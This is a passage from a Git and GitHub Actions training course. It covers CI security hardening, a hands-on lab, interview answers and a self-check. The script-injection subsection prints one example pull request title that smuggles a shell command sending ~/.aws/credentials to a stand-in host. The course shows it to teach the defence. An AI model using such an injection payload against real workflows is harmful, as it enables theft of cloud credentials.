⚠️ For a deployment it is dangerous. Many examples use `group: ${{ github.workflow }}-${{ github.ref }}` for the whole workflow. On `main`, `github.ref` is the same for every push, so a second merge **kills the first deployment in the middle**. The workflow above avoids it: for a push there is no pull request number, `||` takes the unique `run_id`, and nothing is cancelled. The `deploy` job has its own group without cancelling, so a second deployment waits.

### 3.8 🎯 The features worth calling out

**OIDC — the security answer.** The problem: the job must prove to AWS who it is. A stored access key works from any computer until someone deletes it. With **OpenID Connect (OIDC)**, GitHub signs a short-lived token that says "I am repository X, environment production". AWS checks the signature and returns temporary credentials (one hour by default). You configure the trust once, in an IAM role. The steps, the policy document and its common errors are in `week3_infra/04_cicd.md` §2.8.

> "The most important thing here is **OIDC federation instead of stored AWS keys**. GitHub issues a short-lived signed token, AWS trusts GitHub as an identity provider and exchanges it for temporary credentials scoped to a role. **So there is no long-lived `AWS_SECRET_ACCESS_KEY` in repository secrets to leak or rotate.** Leaked static credentials are one of the most common ways into a cloud account, so that's a very high-value change to a pipeline. And the trust policy can be scoped to a specific repo *and* branch or environment, so a fork or a feature branch can't assume the production role."

**`permissions:` — least privilege.** Each job gets an automatic token, `GITHUB_TOKEN`, for the GitHub API. It is limited to the repository and expires with the job. Every action in the job can read it, also without you passing it. What it may do by default depends on a setting: new organisations and personal repositories since 2023 start with read access, older organisations often still give write access to nearly everything. As soon as you write a `permissions:` block, everything that you don't list is set to *none*.

> "I don't rely on the default permissions of `GITHUB_TOKEN`, because they depend on the age and settings of the repository. Setting `permissions: contents: read` at the top and elevating per job is a meaningful hardening step — it limits what a compromised action can do."

**⚠️ `pull_request_target` — the footgun.** Anyone can open a pull request against a public repository, and the workflow then runs *their* code. So GitHub has two events:

| | `pull_request` | `pull_request_target` |
|---|---|---|
| **Workflow file comes from** | The pull request (merged with the base) | The **default branch** of your repository |
| **`checkout` without `ref` gets** | The pull request's code | The default branch |
| **For a fork: token and secrets** | Read-only token, no secrets | Write token possible, **secrets available** |
| **Meant for** | Building and testing | Labels, comments, triage |

Both defaults are safe: either untrusted code without secrets, or trusted code with secrets. The hole is the combination. Someone needs a secret in the tests, uses `pull_request_target`, and adds `ref: ${{ github.event.pull_request.head.sha }}` to the checkout. Now `make test` executes the attacker's `Makefile` with your secrets. This is called a **"pwn request"**, and it has caused several real supply-chain attacks. In 2026 GitHub added two brakes: `actions/checkout` refuses to check out fork code in this event unless you set `allow-unsafe-pr-checkout: true`, and a default policy blocks the event in public repositories that have no policy of their own. Neither covers a `git fetch` in a `run:` step.

> "`pull_request` runs the fork's code, but with a read-only token and without secrets, which is safe. **`pull_request_target` runs in the *base* repo's context with secrets and write access.** By default it checks out the repository's own default branch, so the danger starts when someone points the checkout at the PR's code and executes it: then you've given an attacker your secrets. It exists for legitimate reasons — labelling PRs from forks — but it should never check out and execute PR code."

**Script injection.** The same problem in small. Suppose a step contains `run: echo "PR ${{ github.event.pull_request.title }}"`. The expression is replaced *before* the shell starts. Somebody opens a pull request with this title:

```text
x"; curl https://evil.example/?t=$(cat ~/.aws/credentials | base64); echo "
```

and the shell executes it. It is SQL injection with a shell. The fix is the same idea as a query parameter, pass data as data:

```yaml
- env:
    TITLE: ${{ github.event.pull_request.title }}
  run: echo "PR $TITLE"
```

Titles, branch names, commit messages and issue texts are all untrusted input.

**Pin third-party actions.** `uses: some/action@v1` names a Git tag. A tag is only a name for a commit (§1.5), and its owner can delete it and create it again on another commit. If the account of the maintainer is hacked, `v1` can point to malicious code tomorrow, and it runs with your token and secrets. This happened to the popular `tj-actions/changed-files` in March 2025: nearly all its tags were moved to a commit that printed secrets into the build logs. Two defences:

- **Pin to the full commit SHA**, with the version as a comment (see `setup-uv` above). A SHA can't be moved (§1.2). Weak point: if the action itself uses other actions by tag, those are not pinned.
- **A workflow lockfile**, new in 2026 and now GitHub's first recommendation. The command `gh actions-lock` (an extension of GitHub's command-line tool) writes `.github/workflows/actions.lock`, with the exact commit of every action, *including* the actions used by actions. At run time only the locked commits are allowed. It is the idea of `uv.lock`, for pipelines.

Dependabot, GitHub's update bot, opens pull requests for new versions in both cases. In the workflow above, the actions of GitHub and AWS use a major tag and only the smaller publisher is pinned. That is a common compromise; the strict version pins or locks all of them.

> "A tag is mutable — the maintainer can move it, and a compromised action runs with your secrets. Pinning to a full commit SHA, or using the new workflow lockfile that also covers transitive actions, makes it immutable. That's supply-chain hygiene, and Dependabot can still bump the versions for you."

### 3.9 Not copying the same 40 lines into twelve repositories

- A **reusable workflow** is a whole workflow with `on: workflow_call`. Another workflow calls it as a *job*. Use it for "how every service here is tested and deployed".
- A **composite action** bundles several *steps* in a file `action.yml`. Use it for "check out, install uv, sync".

```yaml
# in the repository acme/ci: .github/workflows/python-test.yml
on:
  workflow_call:
    inputs:
      python:
        type: string
        required: true
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7        # checks out the CALLING repository
      - uses: astral-sh/setup-uv@36300bab3f61b84e19f32b6bd26b7897f3c7e951 # v10.4.2
        with:
          python-version: ${{ inputs.python }}
      - run: uv sync --locked && uv run pytest
```

```yaml
# in each service
on: [pull_request]
permissions:
  contents: read
jobs:
  ci:
    uses: acme/ci/.github/workflows/python-test.yml@v1     # a job with "uses" has no steps
    with:
      python: "3.14"
```

### 3.10 Self-hosted runners

You can install the runner program on your own machine. Reasons: access to a private network, special hardware, or cost at high volume. The price: you patch it, and it isn't clean. A GitHub runner is destroyed after the job. A machine that is reused keeps whatever a job left behind, including a hidden process.

⚠️ **Never use self-hosted runners on public repos** — an attacker's PR executes on your infrastructure, inside your network. For private repositories, use *ephemeral* runners: a new container or machine per job.

### 3.11 The rest, in one line each

- **`environment`** with required reviewers gives you the manual approval gate, and its secrets are only visible to jobs that use it. For private repositories the reviewers need the Enterprise plan.
- **`schedule`** with a cron line starts a workflow at fixed times (UTC unless you add a `timezone`, only on the default branch, and often some minutes late).
- **`timeout-minutes`**: the default is 360. Set it.
- **Debugging**: re-run with "Enable debug logging"; `act` runs workflows locally in Docker, approximately; `actionlint` checks the YAML and expressions, and is a good pre-commit hook.

### 3.12 Alternatives — one line each

**GitLab CI** (YAML in-repo, strong built-in registry/environments) · **Jenkins** (maximum flexibility through plugins, maximum maintenance) · **CircleCI** (hosted, good caching) · **Argo CD**, which is not a CI system but a deployment tool for Kubernetes.

Argo CD stands for **GitOps**: the desired state of the cluster is written in Git, and a program *inside* the cluster compares and corrects continuously. *"The GitOps distinction is worth knowing: push-based CD means your pipeline holds cluster credentials; pull-based means the cluster pulls from Git and nothing outside needs write access to it."* A second benefit: if someone changes the cluster by hand, the tool notices the difference (**drift**) and can undo it.

### 3.13 The section in one minute

An event starts a workflow; its jobs run in parallel on fresh machines and share nothing; steps run in order. Cache keys contain the hash of the lock file. Cancel superseded runs for pull requests, never for deployments. Security: OIDC instead of stored keys, `permissions: contents: read` and more only where needed, never execute pull request code in `pull_request_target`, pass untrusted text through `env`, pin actions by SHA or lockfile, no self-hosted runners for public repositories.

---

## 4. Lab

**Goal:** see the object store, recover "lost" work without thinking, let Git find a bug, and prove how a cache key behaves. **You need:** Git 2.34 or newer, Python 3 and `sha1sum` (on macOS: `shasum`); for part 4 a GitHub account and the `gh` command. **Time:** about 90 minutes. Work in scratch repositories, never in a real one.

### 4.1 Internals

1. Run the commands of §1.1 to §1.6 in `/tmp/gitlab13`. Compare the hashes. If yours differ, check the `export` lines: the hash covers the author and the date.
2. Copy a file and stage it: `cp README.md COPY.md && git add COPY.md && git ls-files --stage`. **Expected:** `COPY.md` and `README.md` have the same hash. **Conclude:** one blob, two names.
3. Run `git cat-file -p HEAD`, then `git commit --amend -m "Raise the fee rate"`, then again. **Expected:** the same `tree`, the same `parent`, another commit hash. **Conclude:** the message is part of the identity.

### 4.2 Recovery drills

In `/tmp/undo13` (§2). Do each until you don't need the text:

```bash
# A. reset too far
git reset --hard HEAD~3 && git reflog -3
git reset --hard 'HEAD@{1}'

# B. deleted branch
git switch -c feature && echo x > g && git add g && git commit -m "feature work" && git switch main
git branch -D feature
git branch feature "$(git rev-parse 'HEAD@{1}')"     # rev-parse prints the hash of a name

# C. commit on a detached HEAD
git checkout HEAD~1 && echo fix > fix.txt && git add . && git commit -m "experiment"
git switch main                                       # read the warning
git branch rescued 'HEAD@{1}'

# D. staged, never committed
echo precious > p.txt && git add p.txt && git reset --hard
git fsck --lost-found                                 # then: git cat-file -p <hash>
```

**Expected:** after A, `git log --oneline` shows c4 again. After B and C, `git log --oneline --all` shows "feature work" and "experiment". **If `HEAD@{1}` is not the right line**, you ran another command in between. Read the reflog and take the hash itself.

### 4.3 Bisect, automated

```bash
mkdir /tmp/bisect13 && cd /tmp/bisect13 && git init -q -b main .
cat > ../check.py <<'PY'
import sys

sys.path.insert(0, ".")
from fees import fee

sys.exit(0 if fee(1100) == 17 else 1)
PY
printf 'def fee(cents: int) -> int:\n    return (cents * 15 + 500) // 1000\n' > fees.py
git add . && git commit -qm "change 1" && git tag v1.0
for i in $(seq 2 1001); do
  [ "$i" = 637 ] && printf 'def fee(cents: int) -> int:\n    return cents * 15 // 1000\n' > fees.py
  echo "$i" > n.txt; git add .; git commit -qm "change $i"
done
export PYTHONDONTWRITEBYTECODE=1        # otherwise Python may use a cached .pyc of another commit
git bisect start HEAD v1.0
git bisect run python3 ../check.py | tee /tmp/bisect.log | tail -8
grep -c running /tmp/bisect.log
git bisect reset
```

A fee of 1.5 % on 1,100 cents is 16.5, rounded 17. Commit 637 removes the rounding. The loop needs some seconds. **Expected:** `change 637` is the first bad commit, after 10 runs.

Then compare the size: `du -sh .git; git gc -q; du -sh .git`. **Expected:** about 14 MB before and 0.8 MB after (§1.8).

### 4.4 A workflow, and a cache that never hits

Start with a small project (`uv` is explained in `tooling/13_toolchain.md` §1):

```bash
uv init --lib payfees && cd payfees
git branch -M main                      # uv may have created "master"; the workflow listens to "main"
uv add --dev pytest ruff mypy
mkdir -p tests .github/workflows
printf 'from payfees import hello\n\n\ndef test_hello() -> None:\n    assert hello() == "Hello from payfees!"\n' > tests/test_hello.py
```

1. Run `uv run pytest`. **Expected:** `1 passed`.
2. Save the workflow of §3.2 as `.github/workflows/ci.yml`. Delete the `deploy` job and the coverage flag line (use `run: uv run pytest`). Set `requires-python = ">=3.13"` in `pyproject.toml` and run `uv lock`, because the matrix starts at 3.13.
3. `git add . && git commit -m "Add CI" && gh repo create payfees --private --source . --push` (creates the repository on GitHub and pushes). Watch it with `gh run watch`.
4. Push an empty commit: `git commit --allow-empty -m "again" && git push`. Open the log of the cache step. **Expected:** the first run says that no cache was found, the second says that it was restored from the key.
5. **Break the key.** Replace `hashFiles('uv.lock')` by `github.sha`, delete the `restore-keys`, and push twice. **Expected:** never a hit, and one new cache per run and Python version (`gh cache list` shows them).
6. Put `restore-keys` back. **Expected:** no exact hit, but the older cache is restored. Explain why (§3.5).
7. Open a pull request, push to it twice within some seconds. **Expected:** the first run is *cancelled*.

**If the workflow doesn't start:** the branch must be called `main`, the file must be in `.github/workflows/`, and a YAML error is shown under the *Actions* tab. For the full version with OIDC and approval you need an AWS account; the steps are in `week3_infra/04_cicd.md` §2.8.

---

## 5. 🎯 Interview answers

**Q: "How does Git store data?"**
> "As a content-addressed object store. There are four types: blobs hold file contents, trees hold directories, commits point to one tree and to their parents, and annotated tags point to an object with a message. Each object is named by the hash of its content, so it can't change, and identical files are stored once. A commit is a snapshot, not a diff. Diffs are computed when you ask. Branches are small files with a commit hash. And because a commit's hash includes its parent's hash, changing one commit changes all the ones after it."

**Q: "Merge vs rebase?"**
> "Merge joins two lines with a commit that has two parents; nothing existing changes. Rebase copies my commits onto a new base. They get new hashes, because the parent hash is part of the identity, which is exactly why the golden rule exists: don't rebase what others have pulled. In practice I rebase my own branch to keep it current, and we squash or merge into main."

**Q: "I committed a secret. What now?"**
> "First: **rotate the secret immediately** — that's the only step that fixes the problem, because you must assume it's compromised the moment it's pushed. Then check the logs of that service for use you can't explain. Removing it from history is cleanup, not remediation: rewrite with `git filter-repo`, force-push, and have everyone re-clone. **GitHub keeps unreachable objects accessible by SHA**, and forks have copies, so on a public repo you should also contact support to purge, and still treat the secret as burned. Then prevention: GitHub push protection, and `gitleaks` as a pre-commit hook and in CI."

(`git filter-repo` is a separate tool that rewrites all commits, for example `git filter-repo --path .env --invert-paths` to remove one file everywhere. BFG is an older alternative. `gitleaks` searches commits for patterns of keys. *Push protection* makes GitHub refuse a push that contains a known kind of secret.)

**Q: "How do you find which commit broke something?"**
> "`git bisect run` with a command that fails on the bug. It's a binary search, so a thousand commits need about ten runs. It works best if each commit on main builds, which is a good argument for small, tested merges. If I already suspect a string or a function, `git log -S` is faster."

**Q: "How do you avoid storing cloud credentials in CI?"** → OIDC federation, §3.8: the CI provider signs a token that names the repository and environment, the cloud checks it and returns credentials that expire.

**Q: "What's the risk with third-party actions?"**
> "They run in my job, with my token and secrets. A version tag can be moved, so a hacked maintainer account becomes my problem, as with `tj-actions/changed-files` in 2025. I pin to commit SHAs or use the workflow lockfile, let Dependabot propose the updates, and give each job only the permissions it needs. And I never execute pull request code in a `pull_request_target` workflow."

---

## 6. Self-check

1. Name Git's four object types and what each holds.
2. Does Git store diffs or snapshots? What follows from that?
3. What *is* a branch, physically?
4. Why does rebase change commit hashes? What's the golden rule that follows?
5. `reset --soft` vs `--mixed` vs `--hard`. Which is safe on a shared branch — and what should you use instead?
6. What is `reflog` and what can it recover?
7. What does `git bisect run` do and how many runs for 1000 commits?
8. What does `git log -S` search for?
9. What is `git rerere` for?
10. Workflow vs job vs step. Are jobs parallel by default?
11. What is OIDC federation in Actions and what problem does it eliminate?
12. Why is `pull_request_target` dangerous?
13. Why pin actions to a SHA?
14. Why never use self-hosted runners on a public repo?
15. You committed a secret — what's the first step, and why isn't rewriting history enough?
16. You reverted a merge and later want the feature back. Why does merging again do nothing?
17. Your dependency cache never hits. Name the likely cause and the right key.
18. Why can `cancel-in-progress: true` with a group based on `github.ref` damage a deployment?

<details markdown="1">
<summary><strong>Answers</strong></summary>

**1.** Blob: the content of one file, without a name. Tree: a directory, a list of names with modes and hashes of blobs or trees. Commit: one tree, zero or more parents, author, committer, message. Tag: a named, dated pointer to an object, usually a commit.

**2.** Snapshots. Each commit points to a complete tree; unchanged files are shared because the same content has the same hash. So any two commits can be compared directly, switching branches doesn't replay changes, and diffs are computed on demand. Packfiles store deltas, but only as compression.

**3.** A file in `.git/refs/heads/` with a 40-character hash and a newline, 41 bytes (or a line in `.git/packed-refs`). Committing moves it to the new commit.

**4.** The hash covers the parent's hash. A new base means a new parent, so a new hash, and the same for all following commits. Golden rule: never rebase commits that others may have, because they keep the originals and get every change twice.

**5.** All three move the branch. Soft keeps index and files, mixed also resets the index, hard also resets the files. None is safe on a shared branch, because others still have the removed commits. Use `git revert`, which adds the opposite commit.

**6.** A local list of all positions of `HEAD` (and of each branch). It recovers commits after a bad reset, a rebase or a deleted branch, for 90 days if reachable and 30 days if not. It can't recover work that was never committed, and a new clone doesn't have it.

**7.** It checks out the middle commit, runs your command, and uses the exit code (0 good, 1–127 bad, 125 skip) to keep one half. About ten runs, because log₂ 1000 ≈ 10.

**8.** For commits that changed the *number of occurrences* of a string, that is, where it was added or removed. `-G` searches changed lines with a regular expression.

**9.** It records how you resolved a conflict and applies the same resolution when the conflict appears again. Useful for a long-lived branch that you rebase often.

**10.** A workflow is a YAML file started by an event. It contains jobs, each on its own machine, parallel unless `needs` orders them. A job contains steps, in order, on the same machine and disk.

**11.** GitHub signs a short-lived token that names the repository and branch or environment. The cloud provider verifies it and returns temporary credentials for one role. It eliminates long-lived cloud keys in repository secrets, which can leak and must be rotated.

**12.** It runs with the base repository's secrets and possibly a write token, although a stranger's pull request started it. If the workflow checks out and executes the pull request's code, the stranger has the secrets. The default checkout (your own default branch) is safe.

**13.** A tag can be moved to other code; a commit SHA can't, because it is calculated from the content. A workflow lockfile does the same and also covers the actions used by actions.

**14.** Anyone can open a pull request, and its code runs on your machine, inside your network. The machine is not destroyed afterwards, so the attacker can stay.

**15.** Rotate the secret. It must be considered known from the moment of the push: clones, forks, caches and GitHub itself still have the old commit, reachable by its SHA.

**16.** The revert removed the effect, but the feature's commits are still ancestors of `main`. Git sees nothing new to merge. Revert the revert first, then merge the additional commits.

**17.** The key contains something that changes in every run, such as `github.sha`. Use the operating system, the Python version and `hashFiles('uv.lock')`, with a prefix in `restore-keys` as the fallback.

**18.** Every push to `main` has the same `github.ref`, so a second merge cancels the first run, even in the middle of its deployment. Use the pull request number for the group with a unique fallback, and a separate group without cancelling for the deployment.

</details>

**Tomorrow: the Python toolchain, then the exam.**
